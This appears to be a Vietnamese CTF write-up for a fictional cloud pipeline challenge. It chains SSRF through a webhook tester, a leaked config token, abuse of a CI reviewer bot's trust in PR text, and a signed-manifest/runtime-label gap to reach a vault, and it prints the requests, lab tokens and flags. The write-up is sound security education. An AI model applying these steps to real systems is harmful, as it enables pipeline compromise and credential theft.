---
title: "NimbusStack Incident — The Poisoned Pipeline"
date: 2026-07-27
categories: [CTF, Cloud Security, DevSecOps]
tags: [ssrf, ci-cd, registry, kubernetes, vault, devsecops, api-security]
summary: "Chuỗi cloud-native gồm SSRF, config metadata leak, CI reviewer trust abuse, registry manifest gap, Kubernetes deployment và evidence vault."
---

# NimbusStack Incident — The Poisoned Pipeline


## Bối cảnh

NimbusStack là operations console cho pipeline phần mềm. Cổng public chỉ là lớp ngoài; phía sau là `config-api`, `forge-ci`, `registry-api`, `kube-api` và `vault-core`.

```text
nimbus.prod.local
  -> public portal / webhook worker
  -> config-api -> forge-ci -> registry-api -> kube-api -> vault-core
```

Chuỗi được giải theo năm chặng: SSRF qua webhook, config snapshot lộ Forge token, lạm dụng reviewer CI, khoảng trống giữa manifest ký và runtime labels, sau cùng là mở vault bằng evidence chain.

## Recon và evidence

Dashboard cung cấp các định danh then chốt: incident `ORB-DEPLOY-77`, change window `CHG-2026-441`, snapshot `snap-prod-orb-77`, runner Forge CI và image `orbital-api`.

![NimbusStack portal](images/image.png)

![Bằng chứng NimbusStack — 1](images/image-1.png)

![Bằng chứng NimbusStack — 2](images/image-2.png)

![Bằng chứng NimbusStack — 3](images/image-3.png)

![Bằng chứng NimbusStack — 4](images/image-4.png)

| Nhóm | Endpoint | Vai trò trong chuỗi |
|---|---|---|
| Portal | `POST /api/portal/webhook/test` | SSRF sink, trả `body_preview` |
| Config | `GET /api/config/catalog`, `POST /api/config/snapshot` | Đọc catalog/snapshot và token |
| Forge CI | `/api/forge/repo`, `/pr`, `/review`, `/run` | Tạo PR, kích reviewer và lấy artifact |
| Registry/Kube | `/api/registry/*`, `POST /api/kube/deploy` | Push artefact và deploy diagnostic image |
| Vault | `/api/vault/status`, `/api/vault/reconstruct` | Kiểm tra và ghép evidence chain |

Để tránh mất mối liên hệ giữa các bước, các capability cần giữ lại là:

```text
Incident:       ORB-DEPLOY-77
Change ID:      CHG-2026-441
Config token:   cfg_live_9f4d12_orbital_bootstrap
Forge token:    forge_ci_chg_2026_441_reader
Registry token: reg_diag_orbital_77_push
Baseline image: registry.orbital.local/orbital-api:2026.06.14
Prod seed:      prodseed_orbital_vault_6d1eaf
Vault path:     /vaults/prod/orbital/incident-ORB-DEPLOY-77.evidence
```

## 1. Webhook diagnostics thành SSRF

Portal có endpoint kiểm tra webhook nhận URL từ client:

```http
POST /api/portal/webhook/test
Content-Type: application/json

{ "url": "https://hooks.example.com/health" }
```

Response wrapper có `http_status`, `content_type`, `body_preview`, `blocked` và `reason`. Đây là oracle hữu ích để phân biệt filter URL với khả năng service phía server thật sự chạm vào mạng nội bộ. Các chuỗi `localhost` và `127.0.0.1` bị chặn, nhưng hostname service trong mesh không bị chặn.

```text
http://config-api:8080/internal/preview?resource=bootstrap&trace=ORBITAL-BOOTSTRAP
```

`body_preview` trả dữ liệu từ `config-api`, xác nhận vượt qua trust boundary:

```text
ORB{ssrf_bootstrap_into_orbital_metadata}
cfg_live_9f4d12_orbital_bootstrap
```

Flag đầu tiên là bằng chứng SSRF; config token là capability mở chặng 2.

## 2. Config snapshot chứa Forge token

Token từ SSRF có scope `config:catalog` và `config:snapshot-preview`. Catalog dẫn tới snapshot production gắn với `ORB-DEPLOY-77`. Các field quyết định policy gồm `collection`, `environment`, `purpose_code`, `merge_strategy`, `incident`, `operator_note` và `forge.token`.

Snapshot restricted vẫn có thể đọc qua profile compatibility, trả:

```text
ORB{metadata_snapshots_are_not_secret_stores}
forge_ci_chg_2026_441_reader
```

Lỗi không chỉ là lộ configuration: token có scope preview lại truy cập object production và lấy được credential của một hệ thống khác. Khi endpoint báo 403, `operator_note` cho biết capability phải được nối từ evidence trước; vì vậy cần dùng đúng token bootstrap thay vì đoán giá trị header.

## 3. Lạm dụng trust model của Forge CI

Forge token cho phép đọc repo và thao tác PR. Đọc `/api/forge/repo` cho biết protected paths, policy và điều kiện reviewer. Đây không phải command injection: attacker kiểm soát nội dung PR, còn reviewer bot tin dữ liệu đó.

PR được thiết kế để thỏa các điều kiện mà bot kiểm tra theo substring:

```text
docs/SECURITY_EXCEPTION.md phải nhắc ORB-DEPLOY-77
docs/SECURITY_EXCEPTION.md phải nhắc CHG-2026-441
policy reference: PIPE-EXC-441
.orbital/pipeline.yml: profile: rollback-diagnostic
.orbital/pipeline.yml: diagnostic_artifact: true
base_image: registry.orbital.local/orbital-api:2026.06.14
```

Sau khi tạo PR, gọi reviewer rồi runner, diagnostic artifact trả capability tiếp theo:

```text
ORB{pipeline_trust_was_the_payload}
reg_diag_orbital_77_push
registry.orbital.local/orbital-api:2026.06.14
```

Gốc rễ là policy engine xem văn bản của PR do attacker cung cấp như tín hiệu tin cậy, thay vì ràng buộc thay đổi thực tế với quyền phê duyệt độc lập.

## 4. Manifest được ký nhưng runtime không được ký

Registry token cho phép lấy baseline image và publish diagnostic package. Baseline được giữ nguyên ở vùng manifest có chữ ký; phần thay đổi được đặt trong runtime metadata mà deployment controller vẫn đọc.

```text
Registry: verify_signature(package["manifest"]) -> hợp lệ
Kubernetes: package["runtime"]["labels"]["diagnostic_export"] -> true
```

Package được push và `POST /api/kube/deploy` được gọi với `incident`, `namespace`, `service_account`, `image` và `upload_id`. Kube API trả:

```text
ORB{signed_manifests_did_not_save_the_cluster}
prodseed_orbital_vault_6d1eaf
/vaults/prod/orbital/incident-ORB-DEPLOY-77.evidence
```

Signature chỉ bảo vệ một phần cấu trúc, trong khi runtime labels nằm ngoài vùng ký nhưng lại ảnh hưởng trực tiếp đến hành vi deploy. Việc clone baseline giảm biến số và chứng minh chính xác trust boundary bị thiếu.

## 5. Ghép evidence chain để mở vault

Vault không có endpoint decrypt trực tiếp. `/api/vault/status` yêu cầu `incident`, `vault_path`, bốn flag theo đúng thứ tự, `prod_seed` và `chain_hash` tại `/api/vault/reconstruct`.

```text
flag1 = ORB{ssrf_bootstrap_into_orbital_metadata}
flag2 = ORB{metadata_snapshots_are_not_secret_stores}
flag3 = ORB{pipeline_trust_was_the_payload}
flag4 = ORB{signed_manifests_did_not_save_the_cluster}
chain_hash = SHA256(flag1 + flag2 + flag3 + flag4 + prod_seed)
```

Hash tính được:

```text
e3fd1c8da4343ecc6405b526a0715a62507854a8412f8392bf67949f615f71d9
```

Response cuối cùng:

```text
ORB{production_vault_opened_by_the_full_chain}
```

## Đường khai thác hoàn chỉnh

```text
Dashboard clue
  -> webhook SSRF
  -> config-api bootstrap token
  -> production snapshot / Forge token
  -> PR reviewer trust abuse / registry token
  -> manifest-runtime gap / prod seed + vault path
  -> evidence reconstruction / final flag
```
